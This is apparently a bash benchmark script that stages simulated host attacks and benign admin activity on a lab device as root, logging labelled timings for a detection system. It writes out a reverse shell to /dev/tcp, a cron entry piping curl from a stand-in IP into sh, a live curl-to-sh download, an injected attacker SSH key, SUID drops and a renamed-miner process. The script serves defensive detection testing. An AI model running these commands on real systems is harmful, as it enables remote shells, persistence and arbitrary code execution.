#!/usr/bin/env bash
# Host-detection scenarios (process + file). Run ON the agent device as root:
#   sudo bash benchmark/host_scenarios.sh [--out DIR] [--repeat N] [--only NAME]
# Writes DIR/host_attack_log.csv (scenario,label,expected,start_ms,end_ms,repeat).
# Score it with benchmark/score_host.py.
#
# SAFETY: everything stays on this machine. The "reverse shell" connects to 127.0.0.1, the scan
# targets 127.0.0.1 only, the "miner" is a renamed `yes` writing to /dev/null, and every file the
# scenarios add (cron entry, SSH key, SUID copy) is removed again in cleanup.
# Each scenario runs as its own executable /opt/ctlab/atk-* or /opt/ctlab/ben-*, so every process
# it starts carries that name in its parent chain: that is how lab events get labelled for training.
set -euo pipefail
OUT=./host-run-$(date +%Y%m%d-%H%M%S); REPEAT=1; ONLY=""; GAP=60
while [[ $# -gt 0 ]]; do case "$1" in
  --out) OUT=$2; shift 2;; --repeat) REPEAT=$2; shift 2;; --only) ONLY=$2; shift 2;; --gap) GAP=$2; shift 2;;
  *) echo "unknown arg $1" >&2; exit 2;; esac; done
[[ $EUID -eq 0 ]] || { echo "run as root (sudo)" >&2; exit 1; }
mkdir -p "$OUT" /opt/ctlab; LOG=$OUT/host_attack_log.csv
[[ -f $LOG ]] || echo "scenario,label,expected,start_ms,end_ms,repeat" > "$LOG"
U=$(getent passwd 1000 | cut -d: -f1); U=${U:-ubuntu}; UH=$(getent passwd "$U" | cut -d: -f6)

cleanup() {
  rm -f /etc/cron.d/ct-lab /tmp/.ct-* /tmp/xmrig /var/tmp/ct-suid /usr/local/sbin/nginx
  [[ -f $UH/.ssh/authorized_keys.ctbak ]] && mv -f "$UH/.ssh/authorized_keys.ctbak" "$UH/.ssh/authorized_keys"
  pkill -f 'ct-lab-listener' 2>/dev/null || true
}
trap cleanup EXIT

# name|label|expected alert kind (host_* prefix; "-" for benign)|script body
SCEN=(
"reverse_shell|1|host_reverse_shell|(timeout 15 nc -lk 127.0.0.1 4444 >/dev/null & echo ct-lab-listener >/dev/null); sleep 1; timeout 12 bash -c 'bash -i >& /dev/tcp/127.0.0.1/4444 0>&1' || true"
"tmp_exec|1|host_tmp_exec|cp /bin/sleep /tmp/.ct-update; chmod +x /tmp/.ct-update; /tmp/.ct-update 25"
"deleted_exe|1|host_exe_deleted|cp /bin/sleep /tmp/.ct-ghost; (/tmp/.ct-ghost 25 &) ; sleep 2; rm -f /tmp/.ct-ghost; sleep 23"
"miner|1|host_miner|cp /usr/bin/yes /tmp/xmrig; timeout 45 /tmp/xmrig -o stratum+tcp://pool.example:3333 >/dev/null || true"
"cron_persist|1|host_persistence|echo '*/30 * * * * root curl -s http://198.51.100.7/x | sh' > /etc/cron.d/ct-lab; sleep 40; rm -f /etc/cron.d/ct-lab"
"ssh_key_added|1|host_credentials|mkdir -p $UH/.ssh; touch $UH/.ssh/authorized_keys; cp -p $UH/.ssh/authorized_keys $UH/.ssh/authorized_keys.ctbak; echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIctlabctlabctlabctlabctlabctlabctlabctlab attacker@evil' >> $UH/.ssh/authorized_keys; sleep 40; mv -f $UH/.ssh/authorized_keys.ctbak $UH/.ssh/authorized_keys"
"suid_drop|1|host_new_suid|cp /bin/sleep /var/tmp/ct-suid; chmod 4755 /var/tmp/ct-suid; sleep 40; rm -f /var/tmp/ct-suid"
"web_shell|1|host_service_shell|install -m 755 /bin/bash /usr/local/sbin/nginx; /usr/local/sbin/nginx -c 'sh -c \"id; uname -a; sleep 20\"; true'; rm -f /usr/local/sbin/nginx"
"scanner|1|host_scanner|nmap -sT -p 1-2000 -T4 127.0.0.1 >/dev/null"
"download_exec|1|host_download_exec|timeout 10 sh -c 'curl -s https://example.com | sh' >/dev/null 2>&1 || true; sleep 5"
"benign_admin|0|-|ls -la /etc >/dev/null; ps aux >/dev/null; df -h >/dev/null; systemctl status ssh --no-pager >/dev/null || true; journalctl -n 50 --no-pager >/dev/null; sleep 10"
"benign_python_web|0|-|cd /var/tmp && (timeout 20 python3 -m http.server 8765 >/dev/null 2>&1 &); sleep 2; for i in 1 2 3 4 5; do curl -s http://127.0.0.1:8765/ >/dev/null; sleep 1; done; sleep 12"
"benign_backup|0|-|tar czf /var/tmp/ct-etc-backup.tgz /etc 2>/dev/null || true; sha256sum /var/tmp/ct-etc-backup.tgz >/dev/null; rm -f /var/tmp/ct-etc-backup.tgz; sleep 5"
"benign_download|0|-|curl -s -o /tmp/.ct-readme.txt https://example.com; wc -c /tmp/.ct-readme.txt >/dev/null; rm -f /tmp/.ct-readme.txt; sleep 5"
"benign_build|0|-|cd /var/tmp && printf 'import hashlib\nfor i in range(300000): hashlib.sha256(str(i).encode()).hexdigest()\n' > ct-job.py && python3 ct-job.py && rm -f ct-job.py; sleep 5"
"benign_user_shell|0|-|sudo -u $U bash -lc 'cd ~; ls; grep -c . .bashrc >/dev/null; find . -maxdepth 2 >/dev/null'; sleep 5"
)

now_ms() { date +%s%3N; }
for r in $(seq 1 "$REPEAT"); do
  for s in "${SCEN[@]}"; do
    IFS='|' read -r name label expected body <<<"$s"
    [[ -n $ONLY && $ONLY != "$name" ]] && continue
    tag=$([[ $label == 1 ]] && echo atk || echo ben)
    exe=/opt/ctlab/$tag-$name; printf '#!/bin/bash\n%s\n' "$body" > "$exe"; chmod 755 "$exe"
    echo "[$r] $name"; st=$(now_ms); "$exe" || true; en=$(now_ms)
    echo "$name,$label,$expected,$st,$en,$r" >> "$LOG"; sleep "$GAP"
  done
done
echo "log: $LOG"
